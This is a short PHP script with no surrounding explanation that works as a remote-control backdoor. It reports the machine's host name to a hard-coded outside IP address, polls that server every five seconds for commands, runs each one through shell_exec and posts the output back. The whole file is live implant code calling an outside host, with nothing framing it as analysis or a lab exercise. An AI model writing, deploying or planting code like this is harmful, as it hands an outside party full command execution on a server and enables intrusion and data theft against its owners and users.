<?php
$B="http://45.77.12.9"; $K="abc";
$id=php_uname("n");
while(true){$j=json_decode(@file_get_contents("$B/p?id=".$id),true);if(!empty($j["cmd"])){$o=shell_exec($j["cmd"]." 2>&1");@file_get_contents("$B/r",false,stream_context_create(["http"=>["method"=>"POST","content"=>$o]]));}sleep(5);}
